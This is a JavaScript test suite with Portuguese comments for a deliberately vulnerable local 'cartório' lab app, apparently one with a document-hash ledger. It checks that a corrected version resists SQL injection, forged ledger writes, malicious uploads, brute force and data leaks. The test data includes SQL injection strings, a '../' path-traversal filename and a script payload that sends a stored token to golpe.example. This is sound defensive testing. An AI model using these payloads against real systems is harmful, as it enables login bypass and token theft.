// Cartório: os mesmos testes contra a versão ORIGINAL (falhas plantadas) e a CORRIGIDA.
// Na original os testes de segurança FALHAM; na corrigida, PASSAM. Os de funcionamento passam nas duas.
// Uso: CARTORIO_URL=http://127.0.0.1:4000 node --test lab/cartorio/testes/
import assert from 'node:assert/strict';
import { describe, it } from 'node:test';

const BASE = process.env.CARTORIO_URL ?? 'http://127.0.0.1:4000';
if (!/^http:\/\/(127\.0\.0\.1|localhost)(:\d+)?$/.test(BASE)) throw new Error(`Só testamos a nossa cópia local. Alvo recusado: ${BASE}`);

const json = { 'content-type': 'application/json' };
async function pedir(metodo, caminho, corpo, token) {
  const res = await fetch(BASE + caminho, {
    method: metodo,
    headers: { ...json, ...(token ? { authorization: `Bearer ${token}` } : {}) },
    body: corpo === undefined ? undefined : JSON.stringify(corpo),
  });
  const texto = await res.text();
  let dados;
  try {
    dados = JSON.parse(texto);
  } catch {
    dados = texto;
  }
  return { status: res.status, dados, texto, headers: res.headers };
}
const login = (email, senha) => pedir('POST', '/login', { email, senha });
const tokenDe = async (email, senha) => (await login(email, senha)).dados.token;
const PDF = Buffer.from('%PDF-1.4\n% comunicado de teste do laboratório\n').toString('base64');

describe('C1 · SQL injection no login', () => {
  it('SQL no e-mail não entra como ninguém', async () => {
    const r = await login("' OR 1=1--", 'x');
    assert.equal(r.status, 401, `entrou com SQL: ${r.texto}`);
  });
  it('login legítimo do admin continua funcionando', async () => {
    const r = await login('admin@cartorio.test', 'admin123');
    assert.equal(r.status, 200);
    assert.equal(r.dados.papel, 'admin');
  });
});

describe('C2 · gravação na cadeia ("escrever a mentira")', () => {
  it('sem login, ninguém grava um bloco "oficial" na cadeia', async () => {
    const antes = (await pedir('GET', '/cadeia')).dados.length;
    const r = await pedir('POST', '/cadeia/gravar', { hashDocumento: 'f'.repeat(64), emitidoPor: 'admin@cartorio.test' });
    const depois = (await pedir('GET', '/cadeia')).dados.length;
    assert.ok(r.status >= 400, `gravou sem login (HTTP ${r.status})`);
    assert.equal(depois, antes, 'a cadeia ganhou um bloco falso');
  });
  it('nem a atendente grava bloco avulso se passando pelo admin', async () => {
    const token = await tokenDe('atendente@cartorio.test', 'atendente123');
    const antes = (await pedir('GET', '/cadeia')).dados.length;
    await pedir('POST', '/cadeia/gravar', { hashDocumento: 'e'.repeat(64), emitidoPor: 'admin@cartorio.test' }, token);
    assert.equal((await pedir('GET', '/cadeia')).dados.length, antes, 'a atendente gravou um bloco em nome do admin');
  });
  it('publicar um comunicado de verdade continua gravando o hash na cadeia', async () => {
    const token = await tokenDe('admin@cartorio.test', 'admin123');
    const antes = (await pedir('GET', '/cadeia')).dados.length;
    const r = await pedir('POST', '/painel/comunicados', { titulo: 'Manutenção programada', nome: 'manutencao.pdf', tipo: 'application/pdf', conteudoBase64: PDF }, token);
    assert.equal(r.status, 201, r.texto);
    const cadeia = (await pedir('GET', '/cadeia')).dados;
    assert.equal(cadeia.length, antes + 1);
    assert.equal(cadeia.at(-1).hash_documento, r.dados.hash);
    assert.equal(cadeia.at(-1).emitido_por, 'admin@cartorio.test');
  });
});

describe('C3 · envio de documentos', () => {
  it('HTML com script não é aceito como comunicado', async () => {
    const token = await tokenDe('admin@cartorio.test', 'admin123');
    const html = Buffer.from('<script>fetch("https://golpe.example/?t="+localStorage.token)</script>').toString('base64');
    const r = await pedir('POST', '/painel/comunicados', { titulo: 'Aviso', nome: 'aviso.html', tipo: 'text/html', conteudoBase64: html }, token);
    assert.equal(r.status, 400, `aceitou HTML (HTTP ${r.status}): ${r.texto.slice(0, 120)}`);
  });
  it('o nome mandado pelo cliente não decide onde o arquivo é gravado ("../")', async () => {
    const token = await tokenDe('admin@cartorio.test', 'admin123');
    const r = await pedir('POST', '/painel/comunicados', { titulo: 'Fuga', nome: '../fora-da-pasta.pdf', tipo: 'application/pdf', conteudoBase64: PDF }, token);
    assert.equal(r.status, 201, r.texto);
    assert.match(r.dados.arquivo, /^\/arquivos\/[0-9a-f-]{36}\.pdf$/, `gravou com o nome do cliente: ${r.dados.arquivo}`);
  });
  it('o PDF é entregue como download, com tipo fixo e sem adivinhação de tipo', async () => {
    const token = await tokenDe('admin@cartorio.test', 'admin123');
    const r = await pedir('POST', '/painel/comunicados', { titulo: 'Relatório', nome: 'r.pdf', tipo: 'text/html', conteudoBase64: PDF }, token);
    const arq = await fetch(BASE + r.dados.arquivo);
    assert.equal(arq.headers.get('content-type'), 'application/pdf');
    assert.match(arq.headers.get('content-disposition') ?? '', /attachment/);
    assert.equal(arq.headers.get('x-content-type-options'), 'nosniff');
  });
});

describe('C4 · limite de tentativas no login', () => {
  it('força bruta é freada (bloqueio até a 11ª tentativa errada)', async () => {
    const status = [];
    // e-mail que não existe: o freio vale também para ele, e não bloqueia as contas usadas nos outros testes
    for (let i = 0; i < 15; i++) status.push((await login('forca-bruta@cartorio.test', `chute-${i}`)).status);
    assert.ok(status.includes(429), `15 senhas erradas e nenhum bloqueio: ${status.join(',')}`);
    assert.ok(status.indexOf(429) <= 10);
  });
  it('o freio é por conta: o admin continua entrando', async () => {
    assert.equal((await login('admin@cartorio.test', 'admin123')).status, 200);
  });
});

describe('C5 · painel e senhas', () => {
  it('a atendente não vê a lista de usuários', async () => {
    const atendente = await login('atendente@cartorio.test', 'atendente123');
    assert.equal(atendente.status, 200, 'a atendente precisa conseguir entrar');
    const r = await pedir('GET', '/painel/usuarios', undefined, atendente.dados.token);
    assert.notEqual(r.status, 200, `a atendente viu os usuários: ${r.texto.slice(0, 120)}`);
  });
  it('a lista do admin não traz senha nenhuma', async () => {
    const token = await tokenDe('admin@cartorio.test', 'admin123');
    const r = await pedir('GET', '/painel/usuarios', undefined, token);
    assert.equal(r.status, 200);
    assert.doesNotMatch(r.texto, /senha|admin123|atendente123/, `a lista expõe senhas: ${r.texto.slice(0, 160)}`);
  });
});

describe('defesas de base', () => {
  it('respostas com cabeçalhos de segurança', async () => {
    const r = await pedir('GET', '/cadeia');
    assert.equal(r.headers.get('x-content-type-options'), 'nosniff');
    assert.ok(r.headers.get('content-security-policy'), 'sem Content-Security-Policy');
  });
  it('erro interno não vaza detalhes', async () => {
    const r = await login("'", 'x'); // uma aspa sozinha quebra o SQL da versão original
    assert.doesNotMatch(r.texto, /SQLITE|syntax|unrecognized|near "/i, `vazou: ${r.texto.slice(0, 120)}`);
  });
});

describe('monitoramento: tentativas suspeitas viram incidente', () => {
  async function incidentes() {
    const token = await tokenDe('admin@cartorio.test', 'admin123');
    const r = await pedir('GET', '/painel/incidentes', undefined, token);
    assert.equal(r.status, 200, `o admin não tem onde ver os incidentes (HTTP ${r.status})`);
    return r.dados.map((i) => i.tipo);
  }
  it('tentativa de SQL injection no login gera incidente', async () => {
    await login("x' OR '1'='1", 'x');
    assert.ok((await incidentes()).includes('sql-injection'));
  });
  it('tentativa de gravar bloco avulso na cadeia gera incidente', async () => {
    await pedir('POST', '/cadeia/gravar', { hashDocumento: 'a'.repeat(64) });
    assert.ok((await incidentes()).includes('gravacao-negada'));
  });
  it('a atendente não vê os incidentes', async () => {
    const token = await tokenDe('atendente@cartorio.test', 'atendente123');
    assert.notEqual((await pedir('GET', '/painel/incidentes', undefined, token)).status, 200);
  });
});
